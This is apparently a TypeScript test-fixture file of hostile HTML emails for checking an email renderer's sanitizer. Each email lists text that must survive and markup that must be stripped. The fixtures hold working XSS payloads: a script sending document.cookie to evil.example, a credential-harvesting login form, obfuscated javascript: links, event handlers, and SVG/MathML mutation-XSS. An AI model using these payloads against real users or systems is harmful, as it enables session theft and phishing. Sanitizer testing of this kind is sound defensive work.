import type { EmailFixture } from "@/mail/fixtures/emails/email-fixture";

const lines = (...rows: string[]) => rows.join("\r\n");

export const HOSTILE_EMAILS: readonly EmailFixture[] = [
  {
    slug: "hostile-scripts-everywhere",
    subject: "Lunch on Thursday?",
    from: "Ines Carvalho <ines.carvalho@mail.example>",
    category: "hostile",
    html: `<html><head><title>Lunch</title><script>document.title = "pwned"; fetch("https://evil.example/c?" + document.cookie)</script><script src="https://evil.example/head.js"></script></head>
<body><p>Hi Rob,</p>
<script>window.top.location = "https://evil.example/"</script>
<p>Are you free for lunch on Thursday? The new noodle place opens at noon.</p>
<noscript><script>alert("noscript")</script><p>Enable scripts to see the menu.</p></noscript>
<svg width="10" height="10"><script>alert("svg")</script><circle cx="5" cy="5" r="4"/></svg>
<p>Let me know,<br>Ines</p></body></html>`,
    text: lines(
      "Hi Rob,",
      "",
      "Are you free for lunch on Thursday? The new noodle place opens at noon.",
      "",
      "Let me know,",
      "Ines"
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Are you free for lunch on Thursday?",
        "The new noodle place opens at noon.",
        "Let me know,",
      ],
      folded: [],
      quoted: false,
      absent: [
        "<script",
        "evil.example/head.js",
        "document.cookie",
        "window.top.location",
      ],
    },
  },
  {
    slug: "hostile-iframe-and-frames",
    subject: "Invoice preview attached inline",
    from: "Accounts <accounts@billing-desk.example>",
    category: "hostile",
    html: `<html><head><title>Invoice</title></head>
<body><p>Dear customer, your invoice preview is shown below.</p>
<iframe src="https://evil.example/invoice" width="600" height="400" style="border:0"></iframe>
<iframe srcdoc="<script>alert(1)</script>"></iframe>
<p>If the preview does not load, contact billing.</p>
</body>
<frameset cols="50%,50%"><frame src="https://evil.example/left"><frame src="https://evil.example/right"></frameset></html>`,
    text: lines(
      "Dear customer, your invoice preview is shown below.",
      "",
      "If the preview does not load, contact billing."
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Dear customer, your invoice preview is shown below.",
        "If the preview does not load, contact billing.",
      ],
      folded: [],
      quoted: false,
      absent: [
        "<iframe",
        "<frame",
        "<frameset",
        "srcdoc",
        "evil.example/invoice",
      ],
    },
  },
  {
    slug: "hostile-login-form",
    subject: "Action required: confirm your mailbox",
    from: "IT Helpdesk <helpdesk@corp-support.example>",
    category: "hostile",
    html: `<html><head><style>.box{width:360px;margin:0 auto;font-family:Arial,sans-serif}.btn{background-color:#0b5fff;color:#ffffff;border:0;padding:10px 24px;font-size:16px}</style></head>
<body><div class="box"><h2 style="font-family:Arial,sans-serif">Sign in to keep your mailbox</h2>
<p>Your mailbox will be suspended unless you confirm your identity today.</p>
<form action="https://evil.example/collect" method="post">
<input type="text" name="user" placeholder="Email address">
<input type="password" name="pass" placeholder="Password">
<input type="hidden" name="token" value="abc123">
<select name="domain"><option>corp.example</option></select>
<textarea name="note"></textarea>
<button type="submit" class="btn">Sign in</button>
<input type="submit" value="Verify now" class="btn">
</form></div></body></html>`,
    text: lines(
      "Sign in to keep your mailbox",
      "",
      "Your mailbox will be suspended unless you confirm your identity today."
    ),
    expected: {
      surface: { light: "paper", dark: "paper" },
      present: [
        "Sign in to keep your mailbox",
        "Your mailbox will be suspended unless you confirm your identity today.",
      ],
      folded: [],
      quoted: false,
      absent: [
        "<form",
        "<input",
        "<button",
        "<select",
        "<textarea",
        "evil.example/collect",
        'type="password"',
        "corp.example",
      ],
    },
  },
  {
    slug: "hostile-meta-refresh",
    subject: "Your parcel is on the way",
    from: "Parcel Notice <notice@parcel-status.example>",
    category: "hostile",
    html: `<html><head><meta http-equiv="refresh" content="0;url=https://evil.example"><meta http-equiv="Refresh" content="5; URL=https://evil.example/second"><meta http-equiv="set-cookie" content="a=b"><title>Parcel</title></head>
<body><p>Your parcel is out for delivery and should arrive before 6pm.</p><p>Tracking number: PX-48213-77</p></body></html>`,
    text: lines(
      "Your parcel is out for delivery and should arrive before 6pm.",
      "",
      "Tracking number: PX-48213-77"
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Your parcel is out for delivery and should arrive before 6pm.",
        "Tracking number: PX-48213-77",
      ],
      folded: [],
      quoted: false,
      absent: ["http-equiv", "<meta", "evil.example"],
    },
  },
  {
    slug: "hostile-javascript-links",
    subject: "Quick links for the team",
    from: "Dev Rel <devrel@toolbox.example>",
    category: "hostile",
    html: `<html><body><p>Quick links for the team:</p>
<ul>
<li><a href="javascript:alert(1)">Plain lowercase</a></li>
<li><a href="JaVaScRiPt:alert(2)">Mixed case</a></li>
<li><a href="java&#x73;cript:alert(3)">Entity encoded</a></li>
<li><a href="java&#115;cript&colon;alert(4)">Decimal entity</a></li>
<li><a href="   javascript:alert(5)">Leading spaces</a></li>
<li><a href="
javascript:alert(6)">Leading newline</a></li>
<li><a href="jav&#x09;ascript:alert(7)">Embedded tab</a></li>
<li><a href="https://toolbox.example/docs">Real docs link</a></li>
</ul></body></html>`,
    text: lines(
      "Quick links for the team:",
      "",
      "Plain lowercase",
      "Mixed case",
      "Entity encoded",
      "Real docs link: https://toolbox.example/docs"
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Quick links for the team:",
        "Plain lowercase",
        "Entity encoded",
        "Real docs link",
      ],
      folded: [],
      quoted: false,
      absent: ["javascript:", "alert(1)", "alert(3)", "alert(5)", "alert(6)"],
    },
  },
  {
    slug: "hostile-vbscript-and-data-links",
    subject: "Download the report",
    from: "Reports <reports@insight-hub.example>",
    category: "hostile",
    html: `<html><body><p>The quarterly report is ready.</p>
<p><a href="vbscript:msgbox(1)">Open in viewer</a></p>
<p><a href="data:text/html,<script>alert(1)</script>">Open preview</a></p>
<p><a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Open preview 2</a></p>
<p><a href="https://insight-hub.example/report/q3">Download the PDF</a></p></body></html>`,
    text: lines(
      "The quarterly report is ready.",
      "",
      "Download the PDF: https://insight-hub.example/report/q3"
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "The quarterly report is ready.",
        "Open in viewer",
        "Download the PDF",
      ],
      folded: [],
      quoted: false,
      absent: ["vbscript:", "data:text/html", "msgbox"],
    },
  },
  {
    slug: "hostile-event-handlers",
    subject: "Photos from the offsite",
    from: "Gwen Takahashi <gwen.takahashi@mail.example>",
    category: "hostile",
    html: `<html><body onload="alert('body')"><p onmouseover="alert('p')">Photos from the offsite are here, hope you enjoy them.</p>
<img src="x" onerror="alert('img')" alt="broken photo">
<div onclick="alert('div')" style="padding:4px">Click anywhere in this box to open the album.</div>
<a href="https://photos.example/offsite" onfocus="alert('a')" onmouseenter="alert('enter')">Open the album</a>
<svg onload="alert('svg')" width="10" height="10"><rect width="10" height="10"/></svg>
<details open ontoggle="alert('toggle')"><summary>Captions</summary>Team dinner on the roof.</details></body></html>`,
    text: lines(
      "Photos from the offsite are here, hope you enjoy them.",
      "",
      "Click anywhere in this box to open the album.",
      "",
      "Open the album: https://photos.example/offsite"
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Photos from the offsite are here, hope you enjoy them.",
        "Click anywhere in this box to open the album.",
        "Open the album",
        "Team dinner on the roof.",
      ],
      folded: [],
      quoted: false,
      absent: [
        "onerror",
        "onload",
        "onmouseover",
        "onclick",
        "onfocus",
        "onmouseenter",
        "ontoggle",
        "alert(",
      ],
    },
  },
  {
    slug: "hostile-base-href",
    subject: "Meeting notes and links",
    from: "Pavel Novak <pavel.novak@mail.example>",
    category: "hostile",
    html: `<html><head><base href="https://evil.example/"><base target="_top"><title>Notes</title></head>
<body><p>Notes from today's planning meeting are in the wiki.</p>
<p><a href="/wiki/planning">Planning notes</a> and <a href="roadmap.html">Roadmap</a></p>
<p><img src="/img/chart.png" alt="Burndown chart"></p>
<p>Thanks, Pavel</p></body></html>`,
    text: lines(
      "Notes from today's planning meeting are in the wiki.",
      "",
      "Planning notes and Roadmap",
      "",
      "Thanks, Pavel"
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Notes from today's planning meeting are in the wiki.",
        "Planning notes",
        "Thanks, Pavel",
      ],
      folded: [],
      quoted: false,
      absent: [
        "<base",
        "evil.example",
        'href="/wiki',
        'href="roadmap',
        'src="/img',
      ],
    },
  },
  {
    slug: "hostile-fixed-position-overlay",
    subject: "Important notice about your account",
    from: "Notice Desk <notice@account-center.example>",
    category: "hostile",
    html: `<html><head><style>
.overlay{position:fixed;top:0;left:0;width:100%;height:100%;background:red;z-index:99999}
.card{width:480px;font-family:Arial,sans-serif}
</style></head>
<body><div class="overlay">Your account has been locked, click here</div>
<div style="position: fixed; top: 0; left: 0; width: 100vw; height: 100vh; z-index: 2147483647; background: rgba(0,0,0,0.9)">Sign in again to continue</div>
<div class="card"><p>This is a routine notice about changes to our terms of service.</p>
<p>No action is needed on your side.</p></div></body></html>`,
    text: lines(
      "This is a routine notice about changes to our terms of service.",
      "",
      "No action is needed on your side."
    ),
    expected: {
      surface: { light: "paper", dark: "paper" },
      present: [
        "This is a routine notice about changes to our terms of service.",
        "No action is needed on your side.",
      ],
      folded: [],
      quoted: false,
      absent: ["position:fixed", "position:sticky", "100vh"],
    },
  },
  {
    slug: "hostile-huge-widths",
    subject: "Spreadsheet export",
    from: "Export Bot <export@sheetworks.example>",
    category: "hostile",
    html: `<html><body>
<table width="5000" border="1" cellpadding="4"><tr><td>Wide table cell with the quarterly totals</td><td>12,400</td></tr></table>
<div style="width:3000px;background-color:#dde8ff">Fixed three thousand pixel block of summary text</div>
<p>${"Supercalifragilistic".repeat(200)}</p>
<img src="https://images.example/export/chart.png" width="9999" height="400" alt="Giant chart">
<p>End of export.</p></body></html>`,
    text: lines(
      "Wide table cell with the quarterly totals 12,400",
      "Fixed three thousand pixel block of summary text",
      "End of export."
    ),
    expected: {
      surface: { light: "paper", dark: "paper" },
      present: [
        "Wide table cell with the quarterly totals",
        "Fixed three thousand pixel block of summary text",
        "End of export.",
      ],
      folded: [],
      quoted: false,
      absent: [],
    },
  },
  {
    slug: "hostile-unclosed-tags",
    subject: "Weekend plans",
    from: "Colm Reilly <colm.reilly@mail.example>",
    category: "hostile",
    html: `<html><body><div><table><tr><td>First cell never closed, but the text must still render.
<b>This bold run is never closed
<p>Second paragraph after the unclosed bold tag.</p>
<div style="color:#336699"><span>Nested spans left open
<a href="https://maps.example/park">Meet at the park</a>`,
    text: lines(
      "First cell never closed, but the text must still render.",
      "This bold run is never closed",
      "Second paragraph after the unclosed bold tag.",
      "Nested spans left open",
      "Meet at the park: https://maps.example/park"
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "First cell never closed, but the text must still render.",
        "Second paragraph after the unclosed bold tag.",
        "Meet at the park",
      ],
      folded: [],
      quoted: false,
      absent: [],
    },
  },
  {
    slug: "hostile-malformed-markup",
    subject: "Re: draft copy",
    from: "Odile Brun <odile.brun@mail.example>",
    category: "hostile",
    html: `<div>Opening line of the draft.</div></div></div>
<p class=intro id=first data-x=1>Unquoted attributes paragraph.</p>
<p<p>Broken paragraph tag text.</p>
<a href="https://one.example/">Outer link <a href="https://two.example/">inner link</a> tail</a>
<div>Visible before the comment.</div>
<!-- this comment never closes <p>Text hidden inside the comment</p>`,
    text: lines(
      "Opening line of the draft.",
      "Unquoted attributes paragraph.",
      "Broken paragraph tag text.",
      "Outer link inner link tail",
      "Visible before the comment."
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Opening line of the draft.",
        "Unquoted attributes paragraph.",
        "Visible before the comment.",
      ],
      folded: [],
      quoted: false,
      absent: ["<script"],
    },
  },
  {
    slug: "hostile-legacy-css-exploits",
    subject: "Newsletter styling test",
    from: "Style Lab <lab@cssbench.example>",
    category: "hostile",
    html: `<html><head><style>
.a{width:expression(alert(1));color:red}
.b{behavior:url(https://evil.example/x.htc)}
.c{-moz-binding:url("https://evil.example/x.xml#xss")}
.d{background:url(javascript:alert(2))}
.visible{font-family:Arial,sans-serif}
</style></head>
<body><p class="a" style="width:expression(alert(3))">Paragraph with an expression width.</p>
<p class="b" style="behavior:url(x.htc)">Paragraph with a behavior.</p>
<p class="c" style="-moz-binding:url(https://evil.example/b.xml#x)">Paragraph with a binding.</p>
<p class="visible">Ordinary paragraph that must stay.</p></body></html>`,
    text: lines(
      "Paragraph with an expression width.",
      "Paragraph with a behavior.",
      "Paragraph with a binding.",
      "Ordinary paragraph that must stay."
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Paragraph with an expression width.",
        "Paragraph with a behavior.",
        "Ordinary paragraph that must stay.",
      ],
      folded: [],
      quoted: false,
      absent: ["expression(", "behavior:", "-moz-binding", "javascript:"],
    },
  },
  {
    slug: "hostile-object-embed-applet",
    subject: "Interactive demo inside",
    from: "Demo Team <demo@flashback.example>",
    category: "hostile",
    html: `<html><body><p>Watch the interactive demo below.</p>
<object data="https://evil.example/demo.swf" type="application/x-shockwave-flash" width="400" height="300"><param name="movie" value="https://evil.example/demo.swf"><p>Fallback text for the object.</p></object>
<embed src="https://evil.example/demo.swf" type="application/x-shockwave-flash" width="400" height="300">
<applet code="Evil.class" codebase="https://evil.example/" width="100" height="100">Applet fallback text.</applet>
<p>Demo ends here.</p></body></html>`,
    text: lines("Watch the interactive demo below.", "", "Demo ends here."),
    expected: {
      surface: { light: "app", dark: "app" },
      present: ["Watch the interactive demo below.", "Demo ends here."],
      folded: [],
      quoted: false,
      absent: [
        "<object",
        "<embed",
        "<applet",
        "<param",
        "evil.example/demo.swf",
      ],
    },
  },
  {
    slug: "hostile-external-stylesheet-and-import",
    subject: "Monthly update",
    from: "Studio Nine <hello@studionine.example>",
    category: "hostile",
    html: `<html><head><link rel="stylesheet" href="https://evil.example/x.css"><link rel="preload" href="https://evil.example/font.woff2" as="font">
<style>@import url("https://evil.example/y.css");
@import "https://evil.example/z.css";
p{font-family:Georgia,serif}</style></head>
<body><p>Here is the monthly update from Studio Nine.</p><p>We shipped three projects and hired two designers.</p></body></html>`,
    text: lines(
      "Here is the monthly update from Studio Nine.",
      "",
      "We shipped three projects and hired two designers."
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Here is the monthly update from Studio Nine.",
        "We shipped three projects and hired two designers.",
      ],
      folded: [],
      quoted: false,
      absent: ["<link", "@import", "evil.example"],
    },
  },
  {
    slug: "hostile-link-targets",
    subject: "Where to find the files",
    from: "Ravi Menon <ravi.menon@mail.example>",
    category: "hostile",
    html: `<html><body><p>Files are on the shared drive:</p>
<p><a href="https://drive.example/files" target="_self">Open in this window</a></p>
<p><a href="https://drive.example/archive" target="_top">Open in top window</a></p>
<p><a href="https://drive.example/old" target="_parent">Open in parent</a></p>
<p><a href="https://drive.example/named" target="somewhere">Open in a named frame</a></p>
<p><a href="https://drive.example/blank" target="_blank">Open in new tab</a></p></body></html>`,
    text: lines(
      "Files are on the shared drive:",
      "",
      "Open in this window: https://drive.example/files",
      "Open in top window: https://drive.example/archive"
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Files are on the shared drive:",
        "Open in this window",
        "Open in top window",
      ],
      folded: [],
      quoted: false,
      absent: [
        'target="_self"',
        'target="_top"',
        'target="_parent"',
        'target="somewhere"',
      ],
    },
  },
  {
    slug: "hostile-svg-animate-and-math-mxss",
    subject: "Vector assets for review",
    from: "Brand Team <brand@vectorworks.example>",
    category: "hostile",
    html: `<html><body><p>Vector assets for review are attached below.</p>
<svg width="40" height="40"><a><circle cx="20" cy="20" r="18"/><animate attributeName="href" to="javascript:alert(1)" begin="0s" dur="1s" fill="freeze"/></a></svg>
<svg><set attributeName="onmouseover" to="alert(1)"/><a xlink:href="javascript:alert(2)"><text x="0" y="12">svg link</text></a></svg>
<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>
<math><mi xlink:href="javascript:alert(3)">x</mi></math>
<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(4)></style></mglyph></form></mtext></math>
<p>Please review by Friday.</p></body></html>`,
    text: lines(
      "Vector assets for review are attached below.",
      "",
      "Please review by Friday."
    ),
    expected: {
      surface: { light: "app", dark: "app" },
      present: [
        "Vector assets for review are attached below.",
        "Please review by Friday.",
      ],
      folded: [],
      quoted: false,
      absent: [
        "javascript:",
        "onerror",
        "onmouseover",
        "<animate",
        "<set",
        "<script",
        "<form",
        "<svg",
        "<math",
      ],
    },
  },
];
